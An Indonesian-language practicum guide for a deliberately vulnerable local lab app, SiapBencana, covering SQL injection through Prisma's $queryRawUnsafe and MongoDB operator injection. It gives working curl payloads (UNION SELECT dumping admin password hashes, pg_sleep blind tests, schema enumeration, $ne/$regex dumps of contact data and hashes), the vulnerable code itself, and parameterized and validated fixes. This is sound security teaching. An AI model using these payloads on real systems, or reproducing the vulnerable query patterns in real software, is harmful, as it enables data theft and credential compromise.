# Panduan Praktik — Eksploitasi SQL Injection & NoSQL Injection pada SiapBencana

Dokumen ini menjelaskan dua kerentanan yang **sengaja ditanamkan** pada project
SiapBencana untuk keperluan praktikum keamanan aplikasi web:

| No | Jenis | Endpoint | Backend data |
|----|-------|----------|--------------|
| 1 | SQL Injection | `GET /api/relawan/search` | PostgreSQL + Prisma (`$queryRawUnsafe`) |
| 2 | NoSQL Injection | `POST /api/relawan/cache-search` | MongoDB (`relawan_cache`) |

> **PERINGATAN**
> Kode pada branch/commit ini **tidak aman untuk production**. Kedua endpoint
> dibuat rentan secara sengaja sebagai target latihan. Jangan deploy ke internet
> publik dan jangan gunakan data asli. Seluruh praktik dilakukan di environment
> lokal milik sendiri.

---

## 1. Ringkasan Tujuan Praktik

Setelah mengikuti panduan ini, praktikan diharapkan mampu:

1. Mengenali pola kode yang rentan terhadap SQL Injection dan NoSQL Injection.
2. Melakukan uji injeksi secara bertahap: recon, verifikasi, eksploitasi, dan
   pengambilan data sensitif.
3. Menjelaskan dampak nyata dari masing-masing kerentanan.
4. Menuliskan perbaikan yang benar (parameterized query dan validasi tipe).

---

## 2. Prasyarat

- Node.js 18+ dan npm
- Docker + Docker Compose (untuk PostgreSQL dan MongoDB lokal)
- `curl` dan `jq` (opsional, untuk merapikan output JSON)

Cek prasyarat:

```bash
node -v
docker --version
curl --version | head -1
jq --version
```

---

## 3. Setup Lab

### 3.1 Jalankan database

Dari root repository:

```bash
docker compose up -d
docker ps
```

Service yang berjalan:

- `siapbencana-postgres` → `localhost:5432` (postgres / password / db `siapbencana`)
- `siapbencana-mongo` → `localhost:27017`

### 3.2 Konfigurasi backend

```bash
cd backend
cp .env.example .env
```

Pastikan nilai berikut ada di `backend/.env`:

```env
DATABASE_URL="postgresql://postgres:password@localhost:5432/siapbencana?schema=public"
PORT=4000
JWT_SECRET="ganti-dengan-secret-yang-sangat-panjang-dan-acak"
CORS_ORIGIN="http://localhost:3000"
MONGODB_URL="mongodb://localhost:27017"
MONGODB_DB="siapbencana"
```

### 3.3 Migrasi, seed, dan jalankan server

```bash
npx prisma generate
npx prisma db push
npm run seed
npm run dev
```

Backend berjalan di `http://localhost:4000`.

Saat start, server akan menyinkronkan data relawan dari PostgreSQL ke koleksi
MongoDB `relawan_cache`. Jika MongoDB belum siap, akan muncul peringatan dan
endpoint NoSQL mengembalikan HTTP 503 sampai MongoDB tersedia.

Verifikasi kesehatan API:

```bash
curl -s http://localhost:4000/api/health | jq
# { "success": true, "message": "OK" }
```

### 3.4 Data uji (dari seed)

| Role | Kode | Password |
|---|---|---|
| Admin | `ADMIN-2025` | `ganti-password-ini` (default `.env.example`) |
| Koordinator | `KOORD-0001` | `koordinator123` |
| Relawan | `SB-100001` … `SB-100012` | `relawan123` |

Data seed memuat 12 relawan, termasuk 2 relawan di kota Bogor.

---

## 4. Kerentanan #1 — SQL Injection

### 4.1 Informasi kerentanan

| Item | Nilai |
|---|---|
| Nama | SQL Injection (UNION-based, boolean-based, time-based) |
| CWE | CWE-89: Improper Neutralization of Special Elements used in an SQL Command |
| Endpoint | `GET /api/relawan/search` |
| Parameter | `kota`, `q` |
| Autentikasi | Tidak perlu (publik) |
| Lokasi kode | `backend/src/controllers/relawan.controller.ts:73` |
| Lokasi route | `backend/src/routes/relawan.routes.ts:22` |

### 4.2 Kode rentan

```ts
// backend/src/controllers/relawan.controller.ts:73
export const searchRelawanRaw = asyncHandler(async (req: Request, res: Response) => {
  const q = String(req.query.q ?? "");
  const kota = String(req.query.kota ?? "");

  let sql = `SELECT r.id, r.kode, r.nama, r.kota, r.provinsi, r.keahlian::text AS keahlian, r.detail, r.kontak, r.status::text AS status, r.verified, r.flags FROM relawan r WHERE 1=1`;
  if (kota) sql += ` AND r.kota = '${kota}'`;
  if (q) sql += ` AND (r.nama ILIKE '%${q}%' OR r.detail ILIKE '%${q}%')`;
  sql += ` ORDER BY r."createdAt" DESC LIMIT 50`;

  const rows = (await prisma.$queryRawUnsafe(sql)) as unknown[];
  res.json({ success: true, total: rows.length, data: rows });
});
```

### 4.3 Akar masalah

Input `kota` dan `q` dari pengguna **disisipkan langsung** ke string SQL lalu
dieksekusi dengan `prisma.$queryRawUnsafe(...)`. `$queryRawUnsafe` tidak
melakukan escaping/parameterisasi, sehingga tanda kutip tunggal (`'`) dari input
dapat menutup literal string dan menyisipkan perintah SQL baru.

Query yang terbentuk saat normal (misal `kota=Bogor`):

```sql
SELECT r.id, r.kode, r.nama, r.kota, r.provinsi,
       r.keahlian::text AS keahlian, r.detail, r.kontak,
       r.status::text AS status, r.verified, r.flags
FROM relawan r
WHERE 1=1 AND r.kota = 'Bogor'
ORDER BY r."createdAt" DESC
LIMIT 50;
```

Karena kolom enum di-cast ke `text`, hasil query mudah digabung dengan `UNION`
dan selalu dapat diserialisasi ke JSON.

### 4.4 Langkah eksploitasi

> Catatan: handler error global mengembalikan pesan generik 500, jadi
> **error-based injection tidak dipakai**. Fokus pada UNION-based,
> boolean-based, dan time-based.

#### Langkah 0 — Recon request normal

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=Bogor" | jq '.total'
```

Output yang diharapkan: `2` (SB-100001 dan SB-100005).

Lihat strukturnya:

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=Bogor" | jq '.data[0]'
```

Field yang dikembalikan: `id, kode, nama, kota, provinsi, keahlian, detail,
kontak, status, verified, flags`.

#### Langkah 1 — Verifikasi injeksi (boolean-based)

Uji kondisi **selalu benar**:

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=Bogor' AND '1'='1" | jq '.total'
# 2
```

Uji kondisi **selalu salah**:

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=Bogor' AND '1'='2" | jq '.total'
# 0
```

Perbedaan `2` vs `0` membuktikan input memengaruhi logika SQL.

#### Langkah 2 — Bypass filter (dump seluruh data)

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=x' OR 1=1--" | jq '.total'
# 12  (seluruh relawan)
```

Query yang dieksekusi:

```sql
... WHERE 1=1 AND r.kota = 'x' OR 1=1--' ORDER BY ... LIMIT 50;
```

`--` mengomentari sisa query, sehingga filter `kota` tidak lagi berlaku.

#### Langkah 3 — UNION-based: mengambil hash password admin

Query asli memilih **11 kolom**. Kita selipkan `UNION SELECT` dengan 11 kolom
yang kompatibel. Kolom `passwordHash` ditempatkan pada posisi kolom `keahlian`
(tipe `text`).

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=x' UNION SELECT id,kode,nama,'-','-',\"passwordHash\",'-','-','-',true,0 FROM admin--" \
  | jq '.data[] | select(.kode | startswith("ADMIN"))'
```

Contoh output:

```json
{
  "id": "clx...",
  "kode": "ADMIN-2025",
  "nama": "Administrator",
  "kota": "-",
  "provinsi": "-",
  "keahlian": "$2a$10$Q2....hash.bcrypt....",
  "detail": "-",
  "kontak": "-",
  "status": "-",
  "verified": true,
  "flags": 0
}
```

Hash admin muncul pada field `keahlian`. Hash ini adalah bcrypt (prefix `$2a$` /
`$2b$`) sehingga bisa diserang offline, misalnya dengan Hashcat mode `3200`
(bcrypt).

Ambil hash koordinator dengan pola yang sama:

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=x' UNION SELECT id,kode,nama,'-','-',\"passwordHash\",'-','-','-',true,0 FROM koordinator--" \
  | jq '.data[] | select(.kode | startswith("KOORD"))'
```

#### Langkah 4 — Time-based blind (pg_sleep)

Jika output tidak langsung terlihat, gunakan delay untuk menguji kebenaran
kondisi. Kondisi benar akan menunda respons 5 detik.

```bash
time curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=Bogor' AND (SELECT 1 FROM pg_sleep(5))=1--" > /dev/null
```

Bandingkan dengan kondisi salah (langsung merespons):

```bash
time curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=Bogor' AND (SELECT 1 FROM pg_sleep(5))=1 AND 1=2--" > /dev/null
```

Time-based sangat berguna untuk menyusun *boolean oracle* guna mengekstrak data
per karakter.

#### Langkah 5 — Enumerasi skema (opsional)

Daftar tabel di schema `public`:

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=x' UNION SELECT table_name,table_schema,'-','-','-','-','-','-','-',true,0 FROM information_schema.tables WHERE table_schema='public'--" \
  | jq -r '.data[] | "\(.id) -> \(.kode)"'
```

Daftar kolom tabel `admin`:

```bash
curl -s -G http://localhost:4000/api/relawan/search \
  --data-urlencode "kota=x' UNION SELECT table_name,column_name,'-','-','-','-','-','-','-',true,0 FROM information_schema.columns WHERE table_name='admin'--" \
  | jq -r '.data[] | "\(.id).\(.kode)"'
```

### 4.5 Dampak

- Kebocoran **seluruh data relawan** (nama, kontak, kota, detail).
- Kebocoran **hash password admin/koordinator**, yang dapat di-crack offline.
- Potensi perubahan/penghapusan data bila database user memiliki hak tulis dan
  penyerang memakai stacked query (tergantung konfigurasi driver).
- Enumerasi skema membuka jalan untuk serangan lanjutan.

### 4.6 Perbaikan

Gunakan **parameterized query** dengan tagged template `$queryRaw` (bukan
`$queryRawUnsafe`), atau gunakan query builder Prisma yang aman.

```ts
export const searchRelawanSafe = asyncHandler(async (req, res) => {
  const q = String(req.query.q ?? "");
  const kota = String(req.query.kota ?? "");

  const rows = await prisma.$queryRaw`
    SELECT id, kode, nama, kota, provinsi,
           keahlian::text AS keahlian, detail, kontak,
           status::text AS status, verified, flags
    FROM relawan
    WHERE (${kota} = '' OR kota = ${kota})
      AND (
        ${q} = ''
        OR nama ILIKE ${"%" + q + "%"}
        OR detail ILIKE ${"%" + q + "%"}
      )
    ORDER BY "createdAt" DESC
    LIMIT 50
  `;
  res.json({ success: true, total: rows.length, data: rows });
});
```

Prinsip tambahan:

- Validasi input dengan Zod (batasi panjang, tolak karakter kontrol).
- Prinsip *least privilege*: user database hanya boleh `SELECT` untuk endpoint baca.
- Jangan pernah memakai `$queryRawUnsafe` / `$executeRawUnsafe` dengan input user.

---

## 5. Kerentanan #2 — NoSQL Injection

### 5.1 Informasi kerentanan

| Item | Nilai |
|---|---|
| Nama | NoSQL Injection (operator injection) |
| CWE | CWE-943: Improper Neutralization of Special Elements in Data Query Logic |
| Endpoint | `POST /api/relawan/cache-search` |
| Body | `kota`, `keahlian`, `nama` |
| Autentikasi | Tidak perlu (publik) |
| Lokasi kode | `backend/src/controllers/cache.controller.ts:41` |
| Lokasi route | `backend/src/routes/relawan.routes.ts:23` |

### 5.2 Kode rentan

```ts
// backend/src/controllers/cache.controller.ts:41
export const searchRelawanCache = asyncHandler(async (req: Request, res: Response) => {
  const { kota, keahlian, nama } = req.body ?? {};
  const col = await getCacheCollection();

  const filter: any = {};
  if (kota !== undefined) filter.kota = kota;
  if (keahlian !== undefined) filter.keahlian = keahlian;
  if (nama !== undefined) filter.nama = nama;

  const rows = await col.find(filter).limit(50).toArray();
  const data = rows.map(({ _id, ...rest }) => rest);

  res.json({ success: true, total: data.length, data });
});
```

### 5.3 Akar masalah

Nilai dari `req.body` dipakai **apa adanya** sebagai nilai query MongoDB. Jika
client mengirim **objek** alih-alih string, objek tersebut diinterpretasikan
sebagai **operator query MongoDB** (`$ne`, `$gt`, `$regex`, `$in`, dan lain-lain).

Contoh: body `{"kota":{"$ne":null}}` menghasilkan filter:

```js
{ kota: { $ne: null } }
```

Artinya "cari semua dokumen yang `kota`-nya tidak null" — bukan pencarian
`kota` bernilai literal `"[object Object]"`. Inilah inti operator injection.

Selain itu, koleksi cache menyimpan **seluruh kolom** hasil query Prisma,
termasuk `passwordHash`, sehingga injeksi ini dapat membocorkan hash password.

### 5.4 Langkah eksploitasi

#### Langkah 0 — Recon request normal

```bash
curl -s -X POST http://localhost:4000/api/relawan/cache-search \
  -H 'Content-Type: application/json' \
  -d '{"kota":"Bogor"}' | jq '{total, kode: [.data[].kode]}'
```

Output yang diharapkan:

```json
{
  "total": 2,
  "kode": ["SB-100001", "SB-100005"]
}
```

#### Langkah 1 — Verifikasi injeksi operator `$ne`

Kirim objek sebagai nilai `kota`:

```bash
curl -s -X POST http://localhost:4000/api/relawan/cache-search \
  -H 'Content-Type: application/json' \
  -d '{"kota":{"$ne":null}}' | jq '.total'
```

Output: `12` — filter `kota` tidak lagi membatasi hasil.

Bandingkan dengan operasi "tidak sama dengan" lain:

```bash
curl -s -X POST http://localhost:4000/api/relawan/cache-search \
  -H 'Content-Type: application/json' \
  -d '{"kota":{"$ne":"Bogor"}}' | jq '.total'
```

Output: `10` (12 relawan dikurangi 2 relawan Bogor).

#### Langkah 2 — Dump seluruh data sensitif (termasuk hash password)

```bash
curl -s -X POST http://localhost:4000/api/relawan/cache-search \
  -H 'Content-Type: application/json' \
  -d '{"kota":{"$ne":null}}' \
  | jq '.data[] | {kode, nama, kontak, passwordHash}'
```

Contoh output (dipotong):

```json
{ "kode": "SB-100001", "nama": "Dr. Rina Kusumawati", "kontak": "081234567890", "passwordHash": "$2a$10$...." }
{ "kode": "SB-100002", "nama": "Budi Santoso", "kontak": "082345678901", "passwordHash": "$2a$10$...." }
```

Semua `kontak` dan `passwordHash` relawan terekspos.

#### Langkah 3 — Enumerasi dengan operator `$regex`

Mendapatkan relawan yang kotanya diawali huruf `B` (Bogor, Bandung, Bekasi):

```bash
curl -s -X POST http://localhost:4000/api/relawan/cache-search \
  -H 'Content-Type: application/json' \
  -d '{"kota":{"$regex":"^B"}}' \
  | jq '[.data[].kota] | unique'
```

Output:

```json
["Bandung", "Bekasi", "Bogor"]
```

`$regex` dapat dipakai sebagai **blind oracle** untuk menebak nilai field per
karakter. Contoh: cek apakah ada nama yang diawali `Dr`:

```bash
curl -s -X POST http://localhost:4000/api/relawan/cache-search \
  -H 'Content-Type: application/json' \
  -d '{"nama":{"$regex":"^Dr"}}' | jq '[.data[].nama]'
```

#### Langkah 4 — Kombinasi operator `$in`

```bash
curl -s -X POST http://localhost:4000/api/relawan/cache-search \
  -H 'Content-Type: application/json' \
  -d '{"keahlian":{"$in":["Medis","Teknik"]}}' \
  | jq '{total, keahlian: [.data[].keahlian] | unique}'
```

### 5.5 Dampak

- Bypass filter pencarian dan **dump seluruh data** relawan.
- Kebocoran **PII** (nama, nomor kontak, lokasi).
- Kebocoran **hash password** seluruh relawan (dapat di-crack offline).
- `$regex` memungkinkan enumerasi data secara bertahap (blind extraction).
- Bila filter di masa depan memakai lebih banyak field, injeksi dapat meluas
  ke field lain tanpa perubahan kode penyerang.

### 5.6 Perbaikan

1. **Validasi tipe** — pastikan nilai berupa string, bukan objek. Gunakan Zod:

```ts
import { z } from "zod";

const cacheSearchSchema = z.object({
  kota: z.string().trim().max(100).optional(),
  keahlian: z.enum(["Medis", "Logistik", "Teknik", "Komunikasi", "Psikologi", "Lainnya"]).optional(),
  nama: z.string().trim().max(100).optional(),
});

export const searchRelawanCacheSafe = asyncHandler(async (req, res) => {
  const { kota, keahlian, nama } = cacheSearchSchema.parse(req.body);
  const col = await getCacheCollection();

  const filter: Record<string, string> = {};
  if (kota) filter.kota = kota;
  if (keahlian) filter.keahlian = keahlian;
  if (nama) filter.nama = nama;

  const rows = await col
    .find(filter, { projection: { passwordHash: 0 } })
    .limit(50)
    .toArray();

  const data = rows.map(({ _id, ...rest }) => rest);
  res.json({ success: true, total: data.length, data });
});
```

2. **Jangan simpan data sensitif di cache.** Simpan hanya field yang dibutuhkan
   untuk pencarian, atau minimal gunakan `projection` untuk menyembunyikan
   `passwordHash`.
3. Tolak body yang bukan objek datar / berisi key berawalan `$`:

```ts
const hasOperator = (obj: unknown): boolean =>
  typeof obj === "object" && obj !== null &&
  Object.keys(obj).some((k) => k.startsWith("$"));

if (hasOperator(req.body)) {
  throw new AppError("Input tidak valid", 400);
}
```

4. Jika memakai Mongoose, aktifkan casting ketat dan schema yang membatasi tipe.

---

## 6. Perbandingan Singkat

| Aspek | SQL Injection | NoSQL Injection |
|---|---|---|
| Instrumen penyebab | String SQL dirakit manual (`$queryRawUnsafe`) | Objek/operator Mongo dipakai langsung |
| Karakter pemicu | `'` dan sintaks SQL | Objek JSON seperti `{"$ne":...}` |
| Teknik utama | UNION, boolean, time-based | Operator injection (`$ne`, `$regex`, `$in`) |
| Data yang bocor | Hash admin/koordinator, seluruh relawan | Seluruh dokumen cache termasuk hash relawan |
| Perbaikan inti | Parameterized query | Validasi tipe + allowlist + projection |

---

## 7. Checklist Laporan Praktikum

- [ ] Screenshot request normal dan responsnya untuk kedua endpoint.
- [ ] Bukti boolean-based `'1'='1` vs `'1'='2` pada SQL Injection.
- [ ] Bukti dump hash admin via `UNION SELECT`.
- [ ] Bukti `pg_sleep` (perbandingan waktu respons).
- [ ] Bukti NoSQL `$ne` mengembalikan seluruh data.
- [ ] Bukti `$regex`/`$in` memfilter data sesuai operator.
- [ ] Analisis akar masalah pada kode (file dan baris).
- [ ] Usulan perbaikan beserta potongan kode yang sudah aman.
- [ ] Kesimpulan dampak dan rekomendasi mitigasi.

---

## 8. Cleanup

Hentikan server (`Ctrl+C`), lalu matikan container:

```bash
docker compose down
```

Untuk menghapus data volume sekaligus:

```bash
docker compose down -v
```
